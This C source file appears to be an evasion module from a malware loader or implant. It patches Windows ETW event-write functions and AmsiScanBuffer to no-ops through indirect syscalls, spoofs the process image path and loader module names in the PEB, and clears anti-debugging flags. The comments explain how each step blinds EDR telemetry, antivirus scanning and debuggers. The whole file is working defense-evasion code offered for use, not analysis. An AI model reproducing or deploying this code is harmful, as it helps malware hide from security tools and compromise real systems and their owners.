#include "Opsec.h"
#include "Common.h"
#include "Structs.h"
#include "ApiHashing.h"
#include "Syscalls.h"

#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)

/* NtProtectVirtualMemory typedef — mirrors the one in Stub.cpp */
typedef NTSTATUS (WINAPI *pfnNtProtect_t)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);

/* Identifies which PatchEtw step failed; caller maps it to a distinct exit code. */
DWORD g_EtwFailStep = 0;

/* ============================================================
 *  Opsec_PatchEtw
 *
 *  Patches six EtwEventWrite* exports in process ntdll to a 3-byte no-op:
 *    EtwEventWrite, EtwEventWriteEx, EtwEventWriteFull, EtwEventWriteString,
 *    EtwEventWriteTransfer, EtwEventWriteNoRegistration.
 *    33 C0    xor eax, eax    (return STATUS_SUCCESS / 0)
 *    C3       ret
 *
 *  Why ETW matters:
 *    HellsHall indirect syscalls bypass user-mode API hooks placed by
 *    EDRs in ntdll stubs. ETW is a separate telemetry channel. This patch
 *    blocks the EtwEventWrite family, but not direct NtTraceEvent calls or
 *    kernel-side telemetry (Kernel-Process, ETW-TI).
 *
 *  Implementation notes:
 *    - GetModuleHandleH(g_Hash_ntdll) resolves the process ntdll, which is
 *      the same image whose .text we want to patch.  Syscalls_Init() also
 *      reads from process ntdll for SSN derivation and trampoline lookup —
 *      both paths converge on the same module.
 *    - NtProtectVirtualMemory is called via HellsHall (indirect syscall +
 *      spoofed call stack) to avoid the EDR's hook on that function.
 *    - NtProtect may round the base address down to page boundary; a
 *      separate variable (pPage) is used so the original pEtw pointer
 *      remains intact for the byte write.
 *    - No RWX: page flips RX → RW (write only), then RW → RX (restore execute).
     *      The page never holds execute + write simultaneously.
 * ============================================================ */
/* Patch one ETW write export to:
 *    33 C0    xor eax, eax    (return STATUS_SUCCESS / 0)
 *    C3       ret
 * Returns 1 patched, 0 not found, -1 protect/write failure. */
static int PatchEtwOne(PBYTE pEtw, DWORD dwProtectSsn, PVOID pProtectTrampoline)
{
    if (!pEtw) return 0;

    pfnNtProtect_t pNtProtect = (pfnNtProtect_t)HellsHallSyscall;

    PVOID  pPage      = (PVOID)pEtw;
    SIZE_T regionSize = 8;
    ULONG  dwOldProtect = 0;

    SetSyscallParams(dwProtectSsn, pProtectTrampoline);
    NTSTATUS st = pNtProtect((HANDLE)-1, &pPage, &regionSize, PAGE_READWRITE, &dwOldProtect);
    if (!NT_SUCCESS(st)) return -1;

    pEtw[0] = 0x33;   /* xor eax, eax */
    pEtw[1] = 0xC0;
    pEtw[2] = 0xC3;   /* ret          */

    pPage      = (PVOID)pEtw;
    regionSize = 8;
    SetSyscallParams(dwProtectSsn, pProtectTrampoline);
    st = pNtProtect((HANDLE)-1, &pPage, &regionSize, PAGE_EXECUTE_READ, &dwOldProtect);
    if (!NT_SUCCESS(st)) {
        /* Retry once: leaving the page RW (non-executable) would fault the
         * next call into this ntdll page. */
        pPage      = (PVOID)pEtw;
        regionSize = 8;
        SetSyscallParams(dwProtectSsn, pProtectTrampoline);
        st = pNtProtect((HANDLE)-1, &pPage, &regionSize, PAGE_EXECUTE_READ, &dwOldProtect);
    }
    if (!NT_SUCCESS(st)) {
        g_OpsecDiag |= OPSEC_DIAG_ETW_RESTORE_FAIL;
        return -1;
    }

    return 1;
}

BOOL Opsec_PatchEtw(void)
{
    g_EtwFailStep = 0;

    HMODULE hNtdll = GetModuleHandleH(g_Hash_ntdll);
    if (!hNtdll) { g_EtwFailStep = 1; return FALSE; }

    DWORD hashes[6] = {
        g_Hash_EtwEventWrite,
        g_Hash_EtwEventWriteEx,
        g_Hash_EtwEventWriteFull,
        g_Hash_EtwEventWriteString,
        g_Hash_EtwEventWriteTransfer,
        g_Hash_EtwEventWriteNoRegistration
    };

    DWORD dwProtectSsn       = 0;
    PVOID pProtectTrampoline = NULL;
    if (!Syscalls_GetParamsByHash(g_Hash_ZwProtectVirtualMemory,
                                  &dwProtectSsn, &pProtectTrampoline))
    { g_EtwFailStep = 3; return FALSE; }

    BOOL primaryPatched = FALSE;

    for (int i = 0; i < 6; i++) {
        PBYTE pEtw = (PBYTE)GetProcAddressH(hNtdll, hashes[i]);
        if (!pEtw) {
            if (i == 0) { g_EtwFailStep = 2; return FALSE; }
            continue;
        }

        int r = PatchEtwOne(pEtw, dwProtectSsn, pProtectTrampoline);
        if (r < 0) {
            if (i == 0) { g_EtwFailStep = 4; return FALSE; }
            g_OpsecDiag |= OPSEC_DIAG_ETW_SECONDARY_FAIL;
            continue;
        }
        if (i == 0) primaryPatched = TRUE;
    }

    return primaryPatched;
}

/* ============================================================
 *  Opsec_PatchAmsi
 *
 *  Patches AmsiScanBuffer in the in-process amsi.dll to:
 *    B8 57 00 07 80   mov eax, 0x80070057   (E_INVALIDARG)
 *    C3               ret
 *
 *  CZYM:  Every AMSI scan (script content, memory buffers handed to
 *         AmsiScanBuffer by instrumentation) returns E_INVALIDARG — the
 *         documented "bad input" error.  Callers treat it as "not scanned",
 *         not as "malicious", so no alert path fires.
 *
 *  DLACZEGO: amsi.dll is present only when the host already initialized AMSI
 *         (PowerShell, .NET, VBScript, etc.); Defender does not inject it into
 *         every process. If it is not mapped, loading it ourselves would create
 *         a fresh, timestamped IOC in the PEB LDR list — hence the strict
 *         "patch only if already present" rule.
 *
 *  JAK:   Same HellsHall NtProtect RX → RW → RX pattern as Opsec_PatchEtw —
 *         no direct call into the (possibly hooked) ntdll export stub.
 * ============================================================ */
BOOL Opsec_PatchAmsi(void)
{
    HMODULE hAmsi = GetModuleHandleH(g_Hash_amsi);
    if (!hAmsi) return TRUE;   /* AMSI not in-process — nothing to do */

    PBYTE pScan = (PBYTE)GetProcAddressH(hAmsi, g_Hash_AmsiScanBuffer);
    if (!pScan) return FALSE;

    DWORD dwProtectSsn       = 0;
    PVOID pProtectTrampoline = NULL;
    if (!Syscalls_GetParamsByHash(g_Hash_ZwProtectVirtualMemory,
                                  &dwProtectSsn, &pProtectTrampoline))
        return FALSE;

    pfnNtProtect_t pNtProtect = (pfnNtProtect_t)HellsHallSyscall;

    PVOID  pPage        = (PVOID)pScan;
    SIZE_T regionSize   = 8;
    ULONG  dwOldProtect = 0;

    SetSyscallParams(dwProtectSsn, pProtectTrampoline);
    NTSTATUS st = pNtProtect((HANDLE)-1, &pPage, &regionSize, PAGE_READWRITE, &dwOldProtect);
    if (!NT_SUCCESS(st)) return FALSE;

    pScan[0] = 0xB8;   /* mov eax, imm32 */
    pScan[1] = 0x57;   /* 0x80070057 = E_INVALIDARG (LE) */
    pScan[2] = 0x00;
    pScan[3] = 0x07;
    pScan[4] = 0x80;
    pScan[5] = 0xC3;   /* ret */

    pPage      = (PVOID)pScan;
    regionSize = 8;
    SetSyscallParams(dwProtectSsn, pProtectTrampoline);
    st = pNtProtect((HANDLE)-1, &pPage, &regionSize, PAGE_EXECUTE_READ, &dwOldProtect);
    if (!NT_SUCCESS(st)) {
        pPage      = (PVOID)pScan;
        regionSize = 8;
        SetSyscallParams(dwProtectSsn, pProtectTrampoline);
        st = pNtProtect((HANDLE)-1, &pPage, &regionSize, PAGE_EXECUTE_READ, &dwOldProtect);
    }
    if (!NT_SUCCESS(st)) {
        g_OpsecDiag |= OPSEC_DIAG_AMSI_RESTORE_FAIL;
        return FALSE;
    }

    return TRUE;
}

/* Persistent backing for the LDR names. The loader's own UNICODE_STRING
 * buffers are usually large enough, but a spoofed name can outgrow them;
 * pointing at static storage (.bss) keeps the names valid for the process lifetime. */
static WCHAR s_spoofFullPath[80];
static WCHAR s_spoofBaseName[64];

/* Replace a UNICODE_STRING in place when it fits; otherwise repoint it at
 * the pre-filled fallback buffer. */
static void SpoofUnicodeString(PUNICODE_STRING pDst, const WCHAR* src,
                               WCHAR* fallback, USHORT fallbackChars) {
    SIZE_T len = custom_wcslen(src);
    USHORT bytes = (USHORT)(len * sizeof(WCHAR));

    if (pDst->Buffer && pDst->MaximumLength >= bytes + sizeof(WCHAR)) {
        custom_memset(pDst->Buffer, 0, pDst->MaximumLength);
        custom_memcpy(pDst->Buffer, src, bytes);
        pDst->Length = bytes;
    } else {
        pDst->Buffer        = fallback;
        pDst->Length        = bytes;
        pDst->MaximumLength = (USHORT)(fallbackChars * sizeof(WCHAR));
    }
}

/* ============================================================
 *  Opsec_SpoofPeb
 *
 *  Modifies PEB->ProcessParameters->ImagePathName and CommandLine, the main
 *  module's LDR names, and clears BeingDebugged/NtGlobalFlag and the process
 *  heap Flags/ForceFlags so module and anti-debug views see the fake path.
 * ============================================================ */
void Opsec_SpoofPeb(const wchar_t* fakePath) {
#if defined(_M_X64)
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#else
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif

    if (!pPeb || !pPeb->ProcessParameters)
        return;

    PRTL_USER_PROCESS_PARAMETERS pParams = pPeb->ProcessParameters;

    SIZE_T pathLen = custom_wcslen(fakePath);
    USHORT byteLen = (USHORT)(pathLen * sizeof(wchar_t));

    if (pParams->ImagePathName.MaximumLength >= byteLen + sizeof(wchar_t)) {
        custom_memset(pParams->ImagePathName.Buffer, 0, pParams->ImagePathName.MaximumLength);
        custom_memcpy(pParams->ImagePathName.Buffer, fakePath, byteLen);
        pParams->ImagePathName.Length = byteLen;
    }

    if (pParams->CommandLine.MaximumLength >= byteLen + sizeof(wchar_t)) {
        custom_memset(pParams->CommandLine.Buffer, 0, pParams->CommandLine.MaximumLength);
        custom_memcpy(pParams->CommandLine.Buffer, fakePath, byteLen);
        pParams->CommandLine.Length = byteLen;
    }

    /* --------------------------------------------------------
     *  LDR names of the main module
     *
     *  ImagePathName/CommandLine are only one view. Module
     *  enumerators (System Informer, EDR sensors, GetModuleFileNameW)
     *  read LDR_DATA_TABLE_ENTRY.BaseDllName/FullDllName. The first
     *  InMemoryOrder entry is the executable.
     *
     *  NOTE: Stub/Structs.h defines the entry as a view based at
     *  InMemoryOrderLinks (offset 0), not at the real entry start —
     *  FullDllName/BaseDllName offsets are relative to that link.
     * -------------------------------------------------------- */
    if (pPeb->Ldr &&
        pPeb->Ldr->InMemoryOrderModuleList.Flink != &pPeb->Ldr->InMemoryOrderModuleList) {

        PLIST_ENTRY pHead = &pPeb->Ldr->InMemoryOrderModuleList;
        PLDR_DATA_TABLE_ENTRY pEntry = NULL;

        for (PLIST_ENTRY pCur = pHead->Flink; pCur != pHead; pCur = pCur->Flink) {
            PLDR_DATA_TABLE_ENTRY pCandidate = CONTAINING_RECORD(
                pCur, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
            if (pCandidate->DllBase == pPeb->Reserved3[1]) {
                pEntry = pCandidate;
                break;
            }
        }

        /* Only fall back to the sole entry. Renaming an arbitrary first module
         * (e.g. kernel32) would make later LoadLibrary calls load a second copy. */
        if (!pEntry && pHead->Flink == pHead->Blink && pHead->Flink != pHead)
            pEntry = CONTAINING_RECORD(pHead->Flink, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);

        if (pEntry) {
            SIZE_T fullLen = custom_wcslen(fakePath);
            if (fullLen >= 79) fullLen = 79;
            custom_memset(s_spoofFullPath, 0, sizeof(s_spoofFullPath));
            custom_memcpy(s_spoofFullPath, fakePath, fullLen * sizeof(WCHAR));

            const WCHAR* pBaseName = fakePath;
            for (const WCHAR* p = fakePath; *p; p++) {
                if (*p == L'\\') pBaseName = p + 1;
            }
            SIZE_T baseLen = custom_wcslen(pBaseName);
            if (baseLen >= 63) baseLen = 63;
            custom_memset(s_spoofBaseName, 0, sizeof(s_spoofBaseName));
            custom_memcpy(s_spoofBaseName, pBaseName, baseLen * sizeof(WCHAR));

            SpoofUnicodeString(&pEntry->FullDllName, s_spoofFullPath, s_spoofFullPath, 80);
            SpoofUnicodeString(&pEntry->BaseDllName, s_spoofBaseName, s_spoofBaseName, 64);
        }
    }

    /* --------------------------------------------------------
     *  Anti-debug: clear PEB fields checked by debuggers/tools
     * -------------------------------------------------------- */

    // 5a. BeingDebugged — read by IsDebuggerPresent() and most AV sandboxes
    pPeb->BeingDebugged = 0;

    // 5b. NtGlobalFlag — set to 0x70 by Windows when a debugger is attached
    //     (FLG_HEAP_ENABLE_TAIL_CHECK | FLG_HEAP_ENABLE_FREE_CHECK | FLG_HEAP_VALIDATE_PARAMETERS)
    //     x64 PEB layout: +0x068=ApiSetMap, +0x0B8=NumberOfProcessors, +0x0BC=NtGlobalFlag
    //     x86 PEB layout: +0x068=NtGlobalFlag
#if defined(_M_X64)
    *(PULONG)((PBYTE)pPeb + 0xBC) = 0;
#else
    *(PULONG)((PBYTE)pPeb + 0x68) = 0;
#endif

    // 5c. ProcessHeap flags — heap instrumentation leaves Flags != 2 and ForceFlags != 0
    //     In Structs.h layout: Reserved4[0]=SubSystemData (+0x028), Reserved4[1]=ProcessHeap (+0x030)
    PVOID pHeap = pPeb->Reserved4[1];
    if (pHeap) {
#if defined(_M_X64)
        *(PULONG)((PBYTE)pHeap + 0x70) = 2;   // Flags: HEAP_GROWABLE only (normal process)
        *(PULONG)((PBYTE)pHeap + 0x74) = 0;   // ForceFlags: none
#else
        *(PULONG)((PBYTE)pHeap + 0x40) = 2;   // Flags x86
        *(PULONG)((PBYTE)pHeap + 0x44) = 0;   // ForceFlags x86
#endif
    }
}
